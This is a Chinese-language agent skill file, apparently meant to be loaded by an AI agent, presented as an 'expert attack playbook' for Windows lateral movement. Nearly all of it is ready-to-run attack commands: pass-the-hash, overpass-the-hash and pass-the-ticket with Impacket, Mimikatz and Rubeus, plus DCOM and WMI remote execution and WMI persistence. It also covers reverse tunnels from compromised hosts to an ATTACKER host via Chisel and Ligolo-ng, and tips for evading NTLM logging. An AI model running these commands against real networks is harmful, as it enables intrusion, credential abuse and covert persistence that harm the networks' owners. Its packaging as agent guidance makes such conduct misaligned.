---
name: windows-lateral-movement
description: >-
  Windows 横向移动——经 PsExec 等在 Windows 主机间跳转时用。
category: system
layer: technique
tags: [technique, system, windows, lateral, movement]
---

# 技能：Windows 横向移动 —— 专家攻击剧本

> **加载判据**：Windows 横向移动专家技术。

## 1. 远程执行方法对比

| 方法 | 端口 | 凭据类型 | 创建服务？ | 磁盘文件？ | OPSEC | 需要管理员？ |
|---|---|---|---|---|---|---|
| **PsExec** | 445 (SMB) | 密码/哈希 | 是（PSEXESVC） | 是（.exe） | 低 | 是 |
| **Impacket smbexec** | 445 | 密码/哈希 | 是（临时服务） | 否 | 中 | 是 |
| **Impacket atexec** | 445 | 密码/哈希 | 否（计划任务） | 否 | 中 | 是 |
| **WMI** | 135+动态 | 密码/哈希 | 否 | 否 | 高 | 是 |
| **WinRM** | 5985/5986 | 密码/哈希/票据 | 否 | 否 | 高 | 是（远程管理） |
| **DCOM** | 135+动态 | 密码/哈希 | 否 | 否 | 高 | 是 |
| **RDP** | 3389 | 密码/哈希（RestrictedAdmin） | 否 | 否 | 低（GUI 会话） | RDP 访问权 |
| **SSH** | 22 | 密码/密钥 | 否 | 否 | 高 | SSH 已启用 |
| **SC** | 445 | 密码/哈希 | 是（自定义服务） | 是 | 低 | 是 |
## 2. PSEXEC 变体

### Impacket PsExec

```bash
# 使用密码
psexec.py DOMAIN/administrator:password@TARGET_IP

# 使用 NTLM 哈希（pass-the-hash）
psexec.py -hashes :NTLM_HASH DOMAIN/administrator@TARGET_IP

# 使用 Kerberos 票据
export KRB5CCNAME=admin.ccache
psexec.py -k -no-pass DOMAIN/administrator@target.domain.com
```

### Impacket smbexec（更隐蔽 —— 不上传二进制文件）

```bash
smbexec.py DOMAIN/administrator:password@TARGET_IP
smbexec.py -hashes :NTLM_HASH DOMAIN/administrator@TARGET_IP
```

### Impacket atexec（计划任务）

```bash
atexec.py DOMAIN/administrator:password@TARGET_IP "whoami"
atexec.py -hashes :NTLM_HASH DOMAIN/administrator@TARGET_IP "whoami"
```

### Sysinternals PsExec

```cmd
PsExec64.exe \\TARGET -u DOMAIN\administrator -p password cmd.exe
PsExec64.exe \\TARGET -s cmd.exe    & REM 以 SYSTEM 身份运行（-s）
PsExec64.exe \\TARGET -accepteula -s -d cmd.exe /c "C:\temp\payload.exe"
```## 3. WMI 横向移动

```bash
# Impacket wmiexec
wmiexec.py DOMAIN/administrator:password@TARGET_IP
wmiexec.py -hashes :NTLM_HASH DOMAIN/administrator@TARGET_IP

# 使用 Kerberos
export KRB5CCNAME=admin.ccache
wmiexec.py -k -no-pass DOMAIN/administrator@target.domain.com
```

```powershell
# PowerShell WMI 进程创建
Invoke-WmiMethod -Class Win32_Process -Name Create -ArgumentList "cmd.exe /c whoami > C:\temp\out.txt" -ComputerName TARGET -Credential $cred

# WMI 事件订阅持久化
$filterArgs = @{
    EventNamespace = 'root\cimv2'; Name = 'Updater';
    QueryLanguage = 'WQL';
    Query = "SELECT * FROM __InstanceModificationEvent WITHIN 60 WHERE TargetInstance ISA 'Win32_PerfFormattedData_PerfOS_System'"
}
$filter = Set-WmiInstance -Namespace root\subscription -Class __EventFilter -Arguments $filterArgs
```## 4. WINRM 横向移动

```bash
# evil-winrm（从 Linux —— 使用密码）
evil-winrm -i TARGET_IP -u administrator -p password

# evil-winrm（使用哈希）
evil-winrm -i TARGET_IP -u administrator -H NTLM_HASH

# evil-winrm（使用 Kerberos）
evil-winrm -i target.domain.com -r DOMAIN.COM
```

```powershell
# PowerShell 远程管理
$cred = Get-Credential
Enter-PSSession -ComputerName TARGET -Credential $cred

# 远程执行命令
Invoke-Command -ComputerName TARGET -Credential $cred -ScriptBlock { whoami }

# 同时针对多个目标
Invoke-Command -ComputerName TARGET1,TARGET2 -Credential $cred -ScriptBlock { hostname; whoami }
```## 5. DCOM 横向移动

隐蔽 —— 使用合法的 COM 对象，不创建服务。

### MMC20.Application

```powershell
$com = [activator]::CreateInstance([type]::GetTypeFromProgID("MMC20.Application","TARGET"))
$com.Document.ActiveView.ExecuteShellCommand("cmd.exe",$null,"/c whoami > C:\temp\out.txt","7")
```

### ShellWindows

```powershell
$com = [activator]::CreateInstance([type]::GetTypeFromCLSID("9BA05972-F6A8-11CF-A442-00A0C90A8F39","TARGET"))
$item = $com.Item()
$item.Document.Application.ShellExecute("cmd.exe","/c whoami > C:\temp\out.txt","C:\Windows\System32",$null,0)
```

### ShellBrowserWindow

```powershell
$com = [activator]::CreateInstance([type]::GetTypeFromCLSID("C08AFD90-F2A1-11D1-8455-00A0C91F3880","TARGET"))
$com.Document.Application.ShellExecute("cmd.exe","/c calc.exe","C:\Windows\System32",$null,0)
```

### Impacket dcomexec

```bash
dcomexec.py DOMAIN/administrator:password@TARGET_IP
dcomexec.py -hashes :NTLM_HASH DOMAIN/administrator@TARGET_IP -object MMC20
```## 6. 哈希传递（PTH）
直接使用 NTLM 哈希，无需知道明文密码。

```bash
# CrackMapExec —— 喷射/检查管理员访问
crackmapexec smb TARGETS -u administrator -H NTLM_HASH

# Impacket 工具（全部支持 -hashes）
psexec.py -hashes :NTLM_HASH DOMAIN/user@TARGET
wmiexec.py -hashes :NTLM_HASH DOMAIN/user@TARGET
smbexec.py -hashes :NTLM_HASH DOMAIN/user@TARGET

# evil-winrm
evil-winrm -i TARGET -u user -H NTLM_HASH

# xfreerdp（必须启用 Restricted Admin 模式）
xfreerdp /v:TARGET /u:administrator /pth:NTLM_HASH /d:DOMAIN
```

```cmd
# Mimikatz PTH（用注入的凭据生成新进程）
sekurlsa::pth /user:administrator /domain:DOMAIN /ntlm:HASH /run:cmd.exe
```

### 为 RDP PTH 启用 Restricted Admin

```cmd
# 在目标上（需要管理员）：启用 restricted admin
reg add HKLM\System\CurrentControlSet\Control\Lsa /v DisableRestrictedAdmin /t REG_DWORD /d 0 /f
```## 7. OVERPASS-THE-HASH（PASS-THE-KEY）

将 NTLM 哈希 → Kerberos TGT → 纯 Kerberos 认证。

```bash
# 用哈希请求 TGT
getTGT.py DOMAIN/user -hashes :NTLM_HASH -dc-ip DC_IP
export KRB5CCNAME=user.ccache

# 或使用 AES256 密钥
getTGT.py DOMAIN/user -aesKey AES256_KEY -dc-ip DC_IP

# 后续所有工具都使用 Kerberos
psexec.py -k -no-pass DOMAIN/user@target.domain.com
wmiexec.py -k -no-pass DOMAIN/user@target.domain.com
```

```cmd
# Mimikatz overpass-the-hash
sekurlsa::pth /user:user /domain:DOMAIN /ntlm:HASH /run:powershell.exe
# 新的 PowerShell 会话 → klist 显示 Kerberos TGT
```

**优势**：纯 Kerberos 认证可规避 NTLM 日志和检测。
## 8. 票据传递（Pass-the-Ticket）```bash
# 使用现有 .ccache 票据
export KRB5CCNAME=/path/to/admin.ccache
psexec.py -k -no-pass DOMAIN/admin@target.domain.com
```

```cmd
# Mimikatz —— 注入 .kirbi 票据
kerberos::ptt ticket.kirbi
# 验证
klist

# Rubeus
Rubeus.exe ptt /ticket:base64_blob
```## 9. 通过已攻陷主机进行跳板

### SSH 隧道 / 端口转发

```bash
# 通过已攻陷主机建立动态 SOCKS 代理
ssh -D 1080 user@COMPROMISED_HOST
# 与 proxychains 配合使用

# 本地端口转发（访问内部服务）
ssh -L 8888:INTERNAL_TARGET:445 user@COMPROMISED_HOST
```

### Chisel（无需 SSH）

```bash
# 在攻击者端（服务端）
chisel server --reverse -p 8080

# 在已攻陷主机（客户端）
chisel client ATTACKER:8080 R:socks
# 在攻击者 1080 端口创建 SOCKS5 代理
```

### Ligolo-ng（现代、快速）

```bash
# 在攻击者端
ligolo-proxy -selfcert -laddr 0.0.0.0:11601

# 在已攻陷主机
ligolo-agent -connect ATTACKER:11601 -retry -ignore-cert

# 在 ligolo 控制台
session          # 选择 agent
start            # 启动隧道
# 添加路由：sudo ip route add INTERNAL_SUBNET/24 dev ligolo
```## 10. 横向移动决策树

```
持有凭据/哈希 —— 需要横向移动
│
├── 你有什么凭据？
│   ├── 明文密码 → 任意方法
│   ├── NTLM 哈希 → PTH 方法（§6）
│   │   ├── 需要更隐蔽？ → 先 Overpass-the-Hash（§7）
│   │   └── 直接使用 → 带 -H 的 psexec/wmiexec/evil-winrm
│   ├── Kerberos 票据 → Pass-the-Ticket（§8）
│   └── AES 密钥 → 带 -aesKey 的 Overpass-the-Hash（§7）
│
├── OPSEC 优先级？
│   ├── 需要高隐蔽
│   │   ├── WMI（无磁盘文件、无服务） → wmiexec（§3）
│   │   ├── DCOM（使用合法 COM） → dcomexec（§5）
│   │   └── WinRM（PowerShell 远程管理） → evil-winrm（§4）
│   ├── 中等隐蔽
│   │   ├── smbexec（不上传二进制文件）（§2）
│   │   └── atexec（计划任务，自动清理）（§2）
│   └── 可接受低隐蔽
│       ├── PsExec（可靠，会创建服务）（§2）
│       └── RDP（交互式 GUI）（§6）
│
├── 需要跳板进入内网？
│   ├── 有 SSH → SSH 隧道 / SOCKS（§9）
│   ├── 无 SSH → Chisel 或 Ligolo-ng（§9）
│   └── 多跳 → 串联 SOCKS 代理
│
├── 目标加固情况？
│   ├── 要求 SMB 签名 → WMI、WinRM 或 DCOM
│   ├── WinRM 被禁用 → WMI 或 DCOM
│   ├── 防火墙阻断 135/445 → RDP 或 SSH
│   └── Restricted Admin 被禁用 → 无法 RDP PTH → 改用其他方法
│
└── 需要在新主机上转储凭据？
    └── 加载 CREDENTIAL_DUMPING.md
```
